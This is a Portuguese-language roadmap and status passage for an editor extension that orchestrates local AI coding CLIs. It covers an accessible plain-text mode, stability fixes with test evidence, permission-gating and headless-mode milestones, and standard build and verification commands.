Oferecer um modo de renderização opt-in do Painel Agêntico e Focus Mode otimizado para leitores de tela: saída em texto plano estruturado (sem depender de layout visual/CSS para transmitir significado), navegável via teclado e com `aria-live` nas atualizações de streaming.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/views/{agentPanelView.ts,focusModeView.ts}`
- `[MODIFY]` `extensions/tarot-core/media/webview/{panel.js,panel.css,focusMode.js}`
- `[NEW]` `extensions/tarot-core/src/test/accessibilityMode.test.ts`

### Critérios de Aceite (DoD)
- [x] Toggle `tarot.accessibility.plainTextMode` (default `false`) renderiza mensagens/diffs em texto plano com `aria-live="polite"` nas atualizações de streaming.
  - `package.json` / `package.nls.json` / `extension.ts`: setting `tarot.accessibility.plainTextMode` (`default: false`) e comando `tarot.accessibility.togglePlainTextMode`; `agentPanelView.ts` e `focusModeView.ts` propagam `plainTextMode` ao vivo via `onDidChangeConfiguration`.
  - `views/accessibilityFormatter.ts`: lógica pura testada (`stripVisualMarkdownToPlainText`, `formatPlainTextDiffCard`, `formatPlainTextMessage`, `computeNextAccessibleFocusIndex`).
  - `media/webview/{panel.js,panel.css,focusMode.js,focusMode.css}`: renderiza mensagens (`<article data-a11y-item="message">`) e diffs (`<section/details data-a11y-item="diff">`) em texto plano estruturado com prefixos explícitos `ADD:`/`DEL:`/`CTX:` e contagens textuais (independente de cor/CSS), `role="log"`, `aria-live="polite"` e região dedicada `#sr-live-announcer` para anúncios de streaming (início, chunks em lotes, tool calls, erros e conclusão).
- [x] Navegação completa por teclado (sem mouse) entre mensagens, diffs e ações do chat quando o modo está ativo.
  - Navegação por teclado sem mouse em ambos o Painel Agêntico e Focus Mode: `ArrowDown`/`ArrowUp`/`Home`/`End` dentro do transcript (`[data-a11y-item]`), atalhos globais `Alt+M` (última mensagem), `Alt+D` (ciclar diffs), `Alt+I` (voltar ao composer) e `Alt+ArrowUp`/`Alt+ArrowDown`, com indicadores de foco de alto contraste (`outline: 2px solid var(--vscode-focusBorder)`). Coberto por `accessibilityMode.test.ts` (364/364 testes verdes).

---

## Fase 7 — Estabilização (Fase S) & Paridade com Kiro (CLI-first)

> Checklist operacional e Release Gate: [`STABILITY_CHECKLIST.md`](./STABILITY_CHECKLIST.md). **Filosofia**: orquestrar CLIs de IA locais (`claude`, `codex`, `agy`, ACP); paridade em UX/fluxos, não em modelos. **Nenhum marco desta fase pode ser cortado.** Versão atual: `0.x-beta`; Stable (Linux) exige Gates `G1–G6` e zero P0/P1.

### Fase S — Débito de Estabilização

| ID | Título | Sev. | Arquivos-alvo | Status |
| :--- | :--- | :---: | :--- | :--- |
| **TD-41** | Smoke E2E real (Code OSS + tarot-core, CLI fake) em CI | **P0** | `extensions/tarot-core/e2e/**`, `.github/workflows/tarot-e2e.yml` | ✅ Corrigido |
| **TD-42** | Contract tests dos adapters + validação contra CLIs reais e matriz de versões | **P0** | `agents/adapters/*.ts`, `src/test/{claude,agy,codex,acp}Adapter.test.ts`, `src/test/{fakeCliHelper,vscodeTestShim}.ts`, `src/test/fixtures/*.cjs` | ✅ Corrigido |
| **TD-43** | `sessionSync` relê só arquivos alterados (`mtime/size`) + backoff de polling | P1 | `agents/sessionSync.ts` | ✅ Corrigido |
| **TD-44** | Higiene de `.tarot/sessions/` (auto `.gitignore`, sessões remotas não viram abas) | P1 | `sessionSync.ts`, `sessionStore.ts` | ✅ Corrigido |
| **TD-45** | Todo timer/watcher/listener em `context.subscriptions` + teste de dispose | P1 | `views/agentPanelView.ts` (fix), 9 arquivos auditados, `src/test/{timerSpy,vscodeViewTestShim}.ts` | ✅ Corrigido |
| **TD-46** | Onboarding sem CLI + `tarot.doctor` (sem segredos) | P1 | `views/{agentPanelView,onboardingState}.ts`, `agents/doctorReport.ts`, `extension.ts` | ✅ Corrigido |
| **TD-47** | Teste real com leitor de tela (Orca/NVDA) do `plainTextMode` | P2 | `docs/STABILITY_CHECKLIST.md` | 📋 Pendente |
| **TD-48** | Empacotamento: smoke do `.deb` em contêiner limpo, Win/macOS = Preview, `SHA256SUMS` | P1 | `.github/workflows/tarot-release.yml`, `resources/linux/debian/{postinst,postrm}.template` | ✅ Corrigido |

**DoD comum**: `pnpm exec gulp compile-extension:tarot-core` sem erros; `node --test "extensions/tarot-core/out/test/**/*.test.js"` verde; item marcado `✅ Corrigido` aqui e em `STABILITY_CHECKLIST.md` no mesmo commit.
- **TD-41**: ✅ 2026-12-04 — Playwright real (`extensions/tarot-core/e2e/`) lança o Code OSS + tarot-core de verdade via `_electron`, cobrindo painel, prompt via `fake-cli.mjs` (stream-json real, não estático), Spec stepper, Focus Mode, workflow run, toggle de acessibilidade e 2 janelas (a cena que de fato pegaria um freeze de renderer). 7/7 passam em 2 execuções locais seguidas e numa execução real do GitHub Actions (`tarot-e2e.yml`), depois de 5 rodadas de correção sobre falhas reais de CI (contenção de CPU, timeout do job, interação com QuickPick/QuickInput) — Gate `G1` fechado, ver `STABILITY_CHECKLIST.md` §2.
- **TD-42**: ✅ 2026-12-09 (Gate `G2` fechado) — cada adapter tem CLI fake determinístico + validação ao vivo sob `TAROT_REAL_CLI=1` passando **28/28** para todos os 4 adapters (`claude 2.1.332`, `codex 0.174.0`, `agy 1.5.27`, `opencode 1.19.6` ACP); `detect()` agora valida baselines de versão para todas as 4 entradas em `detectBinary.ts`. Ver `STABILITY_CHECKLIST.md` §3/§4.
- **TD-43/44**: ✅ 2026-12-04 — com 500 sessões o tick ocioso faz 0 `fs.readFile` (`sessionSyncPerf.test.ts`) e o sync entre janelas via watcher continua < 1 s (`sessionStoreSync.test.ts`, inalterado e verde); `.tarot/sessions/.gitignore` auto-mantido; sessão de outra janela só aparece na lista de persistidas, não vira aba sozinha.
- **TD-45**: ✅ 2026-12-04 — 1 leak real encontrado e corrigido (`agentPanelView.ts`'s `msgSub`/`disposeSub` do webview principal nunca chegavam a `this.disposables`); os outros 8 arquivos auditados já estavam corretos. Teste de dispose por arquivo.
- **TD-46**: ✅ 2026-12-04 — máquina sem nenhum CLI mostra o onboarding (install hints + Re-detect) reaproveitando o empty-state existente do Agent Panel, nunca um painel quebrado; `tarot.doctor` abre relatório Markdown copiável, testado para nunca incluir segredos.
- **TD-48**: ✅ 2026-12-04 — job `smoke-test-linux-deb` roda a sequência instala→lança→desinstala→reinstala em contêiner limpo (`debian:stable-slim`/`ubuntu:24.04`, sem CLIs), `SHA256SUMS` gerado, Windows/macOS rotulados Preview. Achou e corrigiu, de carona, uma violação real do AGENTS.md §2c: `postinst`/`postrm` registravam o apt/GPG da Microsoft em toda instalação.

### Marcos de Paridade (`M7.1–M7.10`, 100% concluído)

| Marco | Título | Prio. | Arquivos-alvo | Status |
| :--- | :--- | :---: | :--- | :--- |
| **M7.1** | Spec Correctness / Property-Based Testing (CLI gera PBT; Tarot executa e exibe *shrunk counter-example*) | P1 | `specs/pbtService.ts`, `specs/specService.ts`, `views/panelSpecCoordinator.ts` | ✅ Corrigido |
| **M7.2** | Markdown Review em Specs (botão *Review*, comentários por trecho, envio em lote) | P1 | `specs/markdownReview.ts`, `specs/markdownReviewCodeLensProvider.ts`, `commands/specCommands.ts` | ✅ Corrigido |
| **M7.3** | Aprovação pré-escrita real onde o CLI permite (ACP `request_permission`, `claude --permission-prompt-tool` via MCP local); demais CLIs mantêm gate pós-escrita *advisory* | P1 | `agents/permissionBridge.ts`, `agents/claudePermissionPromptServer.ts`, `agents/adapters/claudeAdapter.ts`, `permissions/permissionsService.ts`, `agents/types.ts` | ✅ Corrigido |
| **M7.4** | Powers/Skills expandidos (≥ 20 Powers curados offline, importação por Git, *doctor*) — sem marketplace externo | P1 | `powers/powersService.ts`, `powers/powersDoctor.ts`, `commands/powersAndSkillsCommands.ts` | ✅ Corrigido |
| **M7.5** | Comparador multi-CLI ("Run on all"): mesmo prompt em 2–3 CLIs em worktrees, diff lado a lado, aceitar um | P1 | `agents/multiRun.ts`, `git/worktreeManager.ts`, `views/multiRunPanel.ts`, `extension.ts` | ✅ Corrigido |
| **M7.6** | Modo headless/CI (`tarot` CLI fino sobre `workflowEngine`/Specs; `ask` = `deny`) | P1 | `bin/tarot-cli.mts`, `cli/headlessRunner.ts`, `workflows/` | ✅ Corrigido |
| **M7.7** | Auditoria final de paridade: varrer `KIRO_ARCHITECTURE_REFERENCE.md` §4 item a item; lacunas viram novos `M7.x` antes do Stable | P1 | `docs/KIRO_ARCHITECTURE_REFERENCE.md` | ✅ Corrigido |
| **M7.8** | Wiring de hooks `SessionStart`/`SessionEnd`/`PermissionRequest` + `confirm`/`confirmCommand` em runtime | P1 | `hooks/hookEngine.ts`, `agents/permissionBridge.ts`, `views/agentPanelView.ts`, `extension.ts` | ✅ Corrigido |
| **M7.9** | Wiring de `tarot.workflows.useWorkflows` (3 níveis) + orientação de recipes no `turnContextBuilder` | P1 | `config/tarotConfig.ts`, `workflows/workflowViewHelpers.ts`, `views/turnContextBuilder.ts`, `views/agentPanelView.ts` | ✅ Corrigido |
| **M7.10** | Escopo `'agent'` de permissões de Custom Agents em runtime (`profile.permissions` em `TarotPermissionsService`) | P1 | `permissions/policyEngine.ts`, `permissions/permissionsService.ts`, `views/agentPanelView.ts` | ✅ Corrigido |

**Critérios de Aceite (DoD) por marco** (preencher marcando `[x]` com evidência ao concluir, como nos marcos `M6.x`):
- [x] **M7.1**: propriedades extraídas dos critérios EARS; teste PBT gerado pelo CLI escolhido executa com stack detectada; falha mostra contra-exemplo reduzido; PBT opcional por padrão. ✅ 2026-12-04 — a UI do card (`panel.js`, com "Save rule to steering") e o parser de `**Property N:**`/`**Validates:**` (`taskParser.ts`) já existiam, mas nada os disparava; `pbtService.ts` detecta a stack e envolve o prompt de execução com instruções de escrever+rodar o teste PBT, só para tarefas marcadas (opt-in por tarefa, nunca forçado — tarefa sem tag tem prompt idêntico, testado byte a byte).
- [x] **M7.2**: comentários persistidos por trecho; envio em lote gera prompt PT-BR estruturado; respeita Workspace Trust. ✅ 2026-12-04 — persistido por Spec em `.markdown-review-comments.json` (sobrevive a reload); CodeLenses Review/Send/Clear; as 3 ações checam Workspace Trust. Gap residual (sidecar não auto-ignorado no git) corrigido no mesmo dia: `ensureMarkdownReviewGitignore()`.
- [x] **M7.3**: edição pausa **antes** de gravar nos CLIs com canal bidirecional; fallback pós-escrita rotulado; sem bypass de `deny`. ✅ 2026-12-04 — ACP: `session/request_permission` resolve via `resolvePermissionRequest()` (nunca `headless`), mostrando o prompt real Allow/Deny quando a política diz `ask`. `claude` (Supervised): `--permission-mode default` + a flag real `--permission-prompt-tool` (não `--settings`, corrigido no mesmo dia após pesquisar `code.claude.com/docs/en/cli-reference` e confirmar com `TAROT_REAL_CLI=1`), apontando um servidor MCP local descartável, testado de ponta a ponta sem precisar do binário real. `codex`/`agy`: sem ponte, gate pós-escrita agora rotulado "Advisory" na UI (`FileWriteApprovalGate.enforcementKind`). Se a ponte do claude falhar ao iniciar, cai para `acceptEdits` — nunca falha o turno. **Residual ainda em aberto**: o formato exato do argumento `{tool_name,input}` que a ferramenta MCP recebe só é documentado pro `canUseTool` in-process, não pro caminho MCP; não confirmado ao vivo (exigiria gasto real de API) — ver a nota em `claudePermissionPromptServer.ts`.
- [x] **M7.4**: Powers só locais/Git do usuário (Seção 2c do `AGENTS.md`); `doctor` valida manifestos. ✅ 2026-12-09 — catálogo curado offline expandido de 5 para 20 Powers (`powersService.ts`), importação via URL Git preservada com `shell: false` (`installFromGitUrl`), novo comando `tarot.powers.doctor` (`powersDoctor.ts`) valida catálogo curado, diretórios globais e do workspace (respeitando `trusted`), frontmatter/manifestos e `mcp.json`; testado em `powersDoctor.test.ts`.
- [x] **M7.5**: ≥ 2 CLIs em worktrees isolados sem colisão; aceitar um descarta os demais; permissões herdadas. ✅ 2026-12-09 — `TarotMultiRunCoordinator` (`agents/multiRun.ts`) executa 2–3 CLIs em paralelo em worktrees isolados via `worktreeManager.ts` (com `getWorktreeChanges()`), `TarotMultiRunPanel` (`views/multiRunPanel.ts`, CSP estrita + DOM seguro) compara os resultados lado a lado com `vscode.diff`, e `acceptCandidate()` aplica o vencedor respeitando `fs_write` (`deny`/`ask`) enquanto descarta todos os worktrees temporários (comando `tarot.agents.runOnAll` + `/compare`). Testado em `multiRun.test.ts` (também corrigiu bug real de espaço inicial truncado em `parsePorcelainStatusLine`).
- [x] **M7.6**: executa workflow sem UI; exit codes documentados; nenhuma ação `ask` aprovada implicitamente. ✅ 2026-12-09 — `bin/tarot-cli.mts` + `src/cli/headlessRunner.ts` (zero runtime `vscode`) executam `workflow list|validate|run`, `spec list|status|run` e `policy check` sobre `TarotWorkflowEngine`/`TarotSpecService`/`policyEngine` sempre com `{ headless: true }` (`ask` → `deny`), exigindo `--trust` para `.tarot/` do workspace e com exit codes documentados (`0` OK, `1` RUNTIME_ERROR, `2` USAGE_ERROR, `3` PERMISSION_DENIED, `4` PAUSED_NEEDS_INPUT, `5` UNTRUSTED_WORKSPACE). Testado em `headlessCli.test.ts` (in-process + subprocesso real).
- [x] **M7.7**: relatório de lacunas versionado; zero lacuna sem marco. ✅ 2026-12-09 — varredura completa de `docs/KIRO_ARCHITECTURE_REFERENCE.md` §4 versionada na nova §5 do mesmo documento; 3 lacunas reais de wiring em runtime identificadas e convertidas em `M7.8`, `M7.9` e `M7.10`.
- [x] **M7.8**: `SessionStart`/`SessionEnd`/`PermissionRequest` disparados em runtime e `hook.confirm`/`confirmCommand` executados com testes unitários. ✅ 2026-12-09 — `resolveHookConfirmConfig()` (`hookEngine.ts`), `SessionStart`/`SessionEnd` (`agentPanelView.ts`), `PermissionRequest` (`permissionBridge.ts` + `extension.ts`), cobertos em `hookEngine.test.ts` e `permissionBridge.test.ts`.
- [x] **M7.9**: `tarot.workflows.useWorkflows` lido em runtime e refletido no contexto de turno quando `tarot.workflows.enabled === true` (com testes unitários). ✅ 2026-12-09 — `tarotConfig.ts` lê `workflows.enabled` + `workflows.useWorkflows`, `workflowViewHelpers.ts::buildUseWorkflowsContext()` gera a orientação PT-BR para `onlyForLargeTasks`/`asMuchAsPossible` (omitiendo em `onlyWhenAsked` ou opt-in desligado), conectado em `turnContextBuilder.ts`/`agentPanelView.ts`/`extension.ts`; testado em `workflowViewHelpers.test.ts`.
- [x] **M7.10**: `profile.permissions` avaliado no escopo `'agent'` do `TarotPermissionsService` (respeitando `deny > ask > allow` e Workspace Trust, com testes unitários). ✅ 2026-12-09 — `buildAgentScopeRules()` (`policyEngine.ts`) sintetiza `deny` para `excludedTools` e impede que agentes do workspace injetem `allow` (respeitando Workspace Trust e Safe Mode); `setActiveAgentPermissions()` (`permissionsService.ts`) popula o escopo `'agent'` sincronizado em `agentPanelView.ts`; testado em `permissionsService.test.ts`.

### Trilha Complementar — Interoperabilidade Externa Agnóstica (`KI-01–KI-23`, 100% concluído)

- Todas as 23 entregas de interoperabilidade externa (100% BYOA e marca neutra em produção sob `tarot.interop.externalTools.enabled`, incluindo `.tarotignore`, MCP `disabledTools`/`streamable-http`/`approvedEnvVars`, ACP `session/load`/imagens/telemetria, hooks JSON estruturados, globs confinados + `knowledge://`, sandbox Linux `bwrap`, `/upgrade-agent`, migração bidirecional e `/memory` local) foram concluídas e verificadas em [`KIRO_INTEROP_PLAN.md`](./KIRO_INTEROP_PLAN.md) (`512/512` testes unitários + `28/28` testes ao vivo `TAROT_REAL_CLI=1`).

---

## Comandos de Verificação Padrão (Todos os Marcos)

```bash
pnpm exec gulp compile-extension:tarot-core
node --test "extensions/tarot-core/out/test/**/*.test.js"
node extensions/tarot-core/esbuild.mts
! rg -n "innerHTML|shell:\s*true" extensions/tarot-core/src extensions/tarot-core/media
```
